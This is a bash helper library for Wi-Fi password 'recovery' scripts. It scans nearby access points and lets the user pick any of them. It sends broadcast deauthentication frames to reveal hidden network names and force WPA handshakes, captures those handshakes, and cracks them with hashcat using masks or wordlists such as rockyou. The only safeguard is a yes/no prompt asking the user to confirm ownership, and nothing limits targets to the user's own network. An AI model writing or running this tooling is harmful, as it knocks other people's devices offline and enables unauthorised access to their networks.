#!/usr/bin/env bash
#
# lib.sh — shared stages for the local Wi-Fi recovery scripts.
# Sourced by air-recover.sh (deauth method) and hotspot.sh (evil-twin method).
# Not meant to be run on its own.
#
# FOR RECOVERING THE PASSWORD OF A NETWORK YOU OWN / ARE AUTHORISED TO TEST.
#
set -Eeuo pipefail

# ---- tunables (override via environment) ------------------------------------
IFACE="${IFACE:-wlp1s0}"                 # base wireless interface
OUT="${OUT:-$(cd "$(dirname "${BASH_SOURCE[1]:-$0}")" && pwd)}"  # output = the calling script's dir
SCAN_SECS="${SCAN_SECS:-15}"             # network-scan duration
CLIENT_SCAN_SECS="${CLIENT_SCAN_SECS:-10}" # client/station enumeration duration
CAP_ROUNDS="${CAP_ROUNDS:-12}"           # handshake-capture attempts
ROUND_SECS="${ROUND_SECS:-8}"            # seconds per capture round
REVEAL_SECS="${REVEAL_SECS:-30}"         # max seconds to spend de-cloaking a hidden ESSID
PWLEN_DEFAULT="${PWLEN_DEFAULT:-8}"      # default numeric password length

# pick the first wordlist that actually exists as the prompt's default; you can
# always type any other path at the prompt (or set WORDLIST_DEFAULT yourself).
_find_wordlist() {
    local c
    for c in /usr/share/wordlists/rockyou.txt /usr/share/seclists/Passwords/rockyou.txt \
             /usr/share/hashcat/wordlists/rockyou.txt "$HOME/rockyou.txt" \
             "$HOME/wordlists/rockyou.txt"; do
        [[ -r "$c" ]] && { printf '%s' "$c"; return; }
    done
    printf '%s' "/usr/share/wordlists/rockyou.txt"   # fallback shown in the prompt
}
WORDLIST_DEFAULT="${WORDLIST_DEFAULT:-$(_find_wordlist)}"

# expand a leading ~ to $HOME so pasted paths like ~/wordlists/x.txt work.
_expand_path() { local p="$1"; printf '%s' "${p/#\~/$HOME}"; }

# ---- shared state -----------------------------------------------------------
MON_IFACE="" ; DEAUTH_MON="" ; TMP="" ; SESSION="" ; PCAP="" ; HC22000=""
BSSID="" ; CHANNEL="" ; ESSID="" ; SAFE_ESSID="" ; CAP=""
CLIENT_COUNT=0
declare -a PIDS=() ; declare -a CLIENTS=()

log()  { printf '\n\033[1;36m[%s]\033[0m %s\n' "$(date +%H:%M:%S)" "$*"; }
die()  { printf '\n\033[1;31mERROR:\033[0m %s\n' "$*" >&2; exit 1; }
ask()  { local a; read -rp $'\n'"$1"' [y/N] ' a; [[ "$a" =~ ^[Yy]$ ]]; }

# ---- progress UI ------------------------------------------------------------
# countdown SECS [label] — tick SECS..1 down in real time, in place, so a wait
# never looks frozen. Honours a global STOP=1 (set by wireshark.sh on Ctrl+C).
countdown() {
    local secs="$1" label="${2:-waiting}" t
    # not a terminal (piped/logged)? skip the redraws, just wait quietly.
    if [ ! -t 1 ]; then log "$label (${secs}s)..."; sleep "$secs" || true; return 0; fi
    t="$secs"
    while [ "$t" -gt 0 ]; do
        [ "${STOP:-0}" = 1 ] && { printf '\r\033[K'; return 0; }
        printf '\r\033[1;36m  %s\033[0m \033[1m%2ds\033[0m ' "$label" "$t"
        sleep 1 || true
        t=$((t - 1))
    done
    printf '\r\033[K'
}

# spin PID [label] — wait for a background job of unknown duration (convert).
spin() {
    local pid="$1" label="${2:-working}" rc=0
    log "$label..."
    wait "$pid" 2>/dev/null || rc=$?
    return "$rc"
}

# kill our background jobs and restore the radio(s); wired to the caller's traps.
cleanup() {
    local p
    for p in "${PIDS[@]:-}"; do [[ -n "$p" ]] && sudo kill "$p" 2>/dev/null || true; done
    [[ -n "$TMP" ]] && rm -f "$TMP" "$TMP"-*.csv 2>/dev/null || true
    if [[ -n "$MON_IFACE" ]]; then
        log "Restoring wireless interface(s) to managed mode..."
        sudo airmon-ng stop "$MON_IFACE" >/dev/null 2>&1 || true
        [[ -n "$DEAUTH_MON" ]] && sudo airmon-ng stop "$DEAUTH_MON" >/dev/null 2>&1 || true
        sudo systemctl restart NetworkManager >/dev/null 2>&1 || true
    fi
}

need() { local c; for c in "$@"; do command -v "$c" >/dev/null || die "missing dependency: $c"; done; }

confirm_authorised() {
    log "This tool is for recovering YOUR OWN Wi-Fi password only."
    ask "Confirm you own / are authorised to test this network?" || die "aborted by user"
}

# start_monitor <base-iface> -> prints the monitor interface name
start_monitor() {
    local base="$1" mon
    sudo airmon-ng start "$base" >/dev/null
    if   [[ -e "/sys/class/net/${base}mon" ]]; then mon="${base}mon"
    elif [[ -e "/sys/class/net/${base}"    ]]; then mon="$base"
    else mon="$(iw dev 2>/dev/null | awk '/Interface/{print $2}' | grep -m1 mon || true)"; fi
    [[ -n "$mon" && -e "/sys/class/net/$mon" ]] || die "could not determine monitor interface for $base"
    printf '%s' "$mon"
}

# reveal_hidden <bssid> <channel> — try to de-cloak a hidden network's name.
# A hidden AP just omits its ESSID from beacons; the name is NOT encrypted and
# leaks in the clear whenever a client associates or probes. So we lock onto the
# BSSID+channel and send short deauths to nudge any connected device to
# reconnect, then read the ESSID airodump recovers from the reassociation.
# Sets REVEALED to the name on success (empty on failure). For YOUR network only.
REVEALED=""
reveal_hidden() {
    local bssid="$1" ch="$2" tmp csv name line t=0
    REVEALED=""
    log "De-cloaking hidden network $bssid (ch $ch) for up to ${REVEAL_SECS}s..."
    log "Reconnect a device to '$bssid' now (toggle its Wi-Fi) to speed this up."
    tmp="$(mktemp)"
    sudo airodump-ng --bssid "$bssid" --channel "$ch" \
        --output-format csv --write "$tmp" "$MON_IFACE" >/dev/null 2>&1 &
    local ad=$!
    csv="$tmp-01.csv"
    while [ "$t" -lt "$REVEAL_SECS" ]; do
        # a broadcast deauth knocks associated clients off so they re-probe,
        # carrying the real ESSID in the reassociation frames.
        sudo aireplay-ng --deauth 3 -a "$bssid" "$MON_IFACE" >/dev/null 2>&1 || true
        countdown 5 "Revealing hidden name"
        t=$((t + 5))
        [[ -s "$csv" ]] || continue
        name=""
        while IFS= read -r line; do
            [[ -n "$line" ]] && { name="$line"; break; }
        done < <(awk -F',' -v b="$bssid" '
            /Station MAC/ { exit }
            $1 ~ /^ *([0-9A-Fa-f]{2}:){5}/ {
                g=$1; gsub(/^ +| +$/,"",g)
                if (toupper(g)==toupper(b)) { e=$14; gsub(/^ +| +$/,"",e); print e }
            }' "$csv")
        if [[ -n "$name" ]]; then REVEALED="$name"; break; fi
    done
    sudo kill "$ad" 2>/dev/null || true
    wait "$ad" 2>/dev/null || true
    rm -f "$tmp" "$tmp"-*.csv 2>/dev/null || true
    if [[ -n "$REVEALED" ]]; then
        log "Revealed ESSID: '$REVEALED'"
    else
        log "Could not reveal the name — no client associated in time."
        log "The handshake attack still works by BSSID; only the evil-twin clone needs the name."
    fi
}

# scan with MON_IFACE, list the 10 strongest APs, let the user pick one.
# sets BSSID CHANNEL ESSID SAFE_ESSID SESSION CAP HC22000
scan_and_select() {
    local csv scan_pid i n pwr bssid ch essid sel
    # Scan/list loop: you can rescan as many times as you want — handy if you
    # don't like the 10 shown, or you move to a different spot for better signal.
    while :; do
        log "Scanning for ${SCAN_SECS}s..."
        rm -f "$TMP" "$TMP"-*.csv 2>/dev/null || true   # clear any previous rescan
        TMP="$(mktemp)"
        sudo timeout "$SCAN_SECS" airodump-ng \
            --output-format csv --write "$TMP" "$MON_IFACE" >/dev/null 2>&1 &
        scan_pid=$!
        countdown "$SCAN_SECS" "Scanning networks"
        wait "$scan_pid" 2>/dev/null || true
        csv="$TMP-01.csv"

        NETS=()
        [[ -s "$csv" ]] && mapfile -t NETS < <(awk -F',' '
            /Station MAC/ { exit }
            NF >= 14 && $1 ~ /^ *([0-9A-Fa-f]{2}:){5}/ {
                for (i=1;i<=14;i++) gsub(/^ +| +$/,"",$i)
                if ($4 ~ /^[0-9]+$/)
                    printf "%d\t%s\t%s\t%s\n", ($9==""?-99:$9), $1, $4, ($14==""?"<hidden>":$14)
            }' "$csv" | sort -t$'\t' -k1 -rn | head -10)

        if [[ "${#NETS[@]}" -eq 0 ]]; then
            log "No networks found this time."
        else
            printf '\n  %-3s %-18s %-4s %-6s %s\n' "#" "BSSID" "CH" "PWR" "ESSID"
            printf '  %s\n' "------------------------------------------------------------"
            i=1
            for n in "${NETS[@]}"; do
                IFS=$'\t' read -r pwr bssid ch essid <<< "$n"
                printf '  %-3s %-18s %-4s %-6s %s\n' "$i" "$bssid" "$ch" "$pwr" "$essid"
                ((i++)) || true
            done
        fi

        read -rp $'\nPick a network number, or [r] to rescan: ' sel
        if [[ "$sel" =~ ^[Rr]$ ]]; then
            log "Rescanning — move to a new spot now if you want different networks."
            continue
        fi
        if [[ "$sel" =~ ^[0-9]+$ && "$sel" -ge 1 && "$sel" -le "${#NETS[@]}" ]]; then
            break
        fi
        log "Not a valid choice — type a number from the list, or 'r' to rescan."
    done
    IFS=$'\t' read -r _ BSSID CHANNEL ESSID <<< "${NETS[$((sel-1))]}"
    log "Target: $ESSID  ($BSSID, ch $CHANNEL)"

    # Hidden network? Offer to de-cloak the name before going further.
    if [[ "$ESSID" == "<hidden>" ]]; then
        if ask "'$BSSID' is hidden. Try to reveal its real name first?"; then
            reveal_hidden "$BSSID" "$CHANNEL"
            [[ -n "$REVEALED" ]] && ESSID="$REVEALED"
        fi
    fi

    SAFE_ESSID="$(tr -cd '[:alnum:]_.-' <<< "$ESSID")"; SAFE_ESSID="${SAFE_ESSID:-target}"
    SESSION="$OUT"
    CAP="$SESSION/${SAFE_ESSID}_handshake"
    HC22000="$SESSION/${SAFE_ESSID}_handshake.hc22000"
    rm -f "$CAP"-*.cap "$HC22000" 2>/dev/null || true   # clear stale files for this ESSID
}

# count_clients — short targeted scan that enumerates the stations currently
# associated with the chosen AP, so you know whether a deauth has anything to
# kick before you spend rounds on it.
# Populates CLIENTS (station MACs) and CLIENT_COUNT.
count_clients() {
    local secs="${1:-$CLIENT_SCAN_SECS}" tmp csv
    log "Counting devices connected to '$ESSID' ($BSSID, ch $CHANNEL) over ${secs}s..."
    tmp="$(mktemp)"
    sudo timeout "$secs" airodump-ng --bssid "$BSSID" --channel "$CHANNEL" \
        --output-format csv --write "$tmp" "$MON_IFACE" >/dev/null 2>&1 &
    local cc_pid=$!
    countdown "$secs" "Counting devices"
    wait "$cc_pid" 2>/dev/null || true
    csv="$tmp-01.csv"
    CLIENTS=() ; CLIENT_COUNT=0
    if [[ -s "$csv" ]]; then
        mapfile -t CLIENTS < <(awk -F',' -v bssid="$BSSID" '
            f && NF >= 6 {
                gsub(/^ +| +$/,"",$1); gsub(/^ +| +$/,"",$6)
                if (toupper($6) == toupper(bssid) && $1 ~ /^([0-9A-Fa-f]{2}:){5}/)
                    print $1
            }
            /Station MAC/ { f = 1 }
        ' "$csv")
    fi
    rm -f "$tmp" "$tmp"-*.csv 2>/dev/null || true
    CLIENT_COUNT="${#CLIENTS[@]}"

    if [[ "$CLIENT_COUNT" -eq 0 ]]; then
        log "No connected devices seen on '$ESSID' in ${secs}s."
        log "A deauth can only force a handshake when a device is connected — with"
        log "zero clients the capture rounds will almost certainly find nothing."
    else
        log "$CLIENT_COUNT device(s) connected to '$ESSID' ($BSSID):"
        local c; for c in "${CLIENTS[@]}"; do printf '      \033[1;33m- %s\033[0m\n' "$c"; done
    fi
}

# have_handshake <capfile> -> 0 if it holds usable EAPOL/PMKID for cracking.
# Uses hcxpcapngtool so it also detects evil-twin M1+M2 half-handshakes.
have_handshake() {
    local cap="$1" t; [[ -s "$cap" ]] || return 1
    t="$(mktemp)"
    hcxpcapngtool -o "$t" "$cap" >/dev/null 2>&1 || true
    local ok=1; [[ -s "$t" ]] && ok=0
    rm -f "$t"; return "$ok"
}

# gate 1 — ask before converting PCAP to HC22000. returns non-zero if declined.
convert_gate() {
    ask "Convert the capture to hashcat .hc22000 format?" || { log "Stopping. Capture kept at: $PCAP"; return 1; }
    hcxpcapngtool -o "$HC22000" "$PCAP" >/dev/null 2>&1 &
    spin $! "Converting capture" || true
    [[ -s "$HC22000" ]] || die "conversion produced no usable hash (handshake may be incomplete)"
    log "Wrote: $HC22000"
}

_run_hashcat() { log "Running: hashcat -m 22000 $*"; hashcat -m 22000 "$@" --status || true; }

# gate 2 — ask before cracking, then offer an attack strategy.
crack_gate() {
    ask "Brute-force the hash now with hashcat?" || { log "Stopping. Hash kept at: $HC22000"; return 0; }

    cat <<EOF

  Attack strategy:
    1) Numeric PIN       - all digits, length you choose (default $PWLEN_DEFAULT)
    2) Custom mask       - pin the parts you remember, e.g. 2024?d?d?d?d
                           tokens: ?d digit  ?l lower  ?u upper  ?s symbol  ?a any
    3) Wordlist + rules  - e.g. rockyou.txt, with an optional hashcat rule file
EOF
    local choice; read -rp "  Choose [1]: " choice; choice="${choice:-1}"
    case "$choice" in
        1)  local len; read -rp "  Digits [$PWLEN_DEFAULT]: " len
            [[ "$len" =~ ^[0-9]+$ ]] || len="$PWLEN_DEFAULT"
            _run_hashcat -a 3 "$HC22000" "$(printf '?d%.0s' $(seq 1 "$len"))" ;;
        2)  local mask; read -rp "  Mask: " mask
            [[ -n "$mask" ]] || die "empty mask"
            _run_hashcat -a 3 "$HC22000" "$mask" ;;
        3)  local wl rule
            while :; do
                read -rp "  Wordlist path [$WORDLIST_DEFAULT]: " wl; wl="${wl:-$WORDLIST_DEFAULT}"
                wl="$(_expand_path "$wl")"
                [[ -r "$wl" ]] && break
                printf '  not readable: %s — type another path.\n' "$wl"
            done
            read -rp "  Rule file (blank = none): " rule; rule="$(_expand_path "$rule")"
            if [[ -n "$rule" ]]; then
                [[ -r "$rule" ]] || die "rule file not readable: $rule"
                _run_hashcat -a 0 "$HC22000" "$wl" -r "$rule"
            else
                _run_hashcat -a 0 "$HC22000" "$wl"
            fi ;;
        *)  die "invalid choice" ;;
    esac

    log "Recovered password(s):"
    hashcat -m 22000 "$HC22000" --show 2>/dev/null || true
}
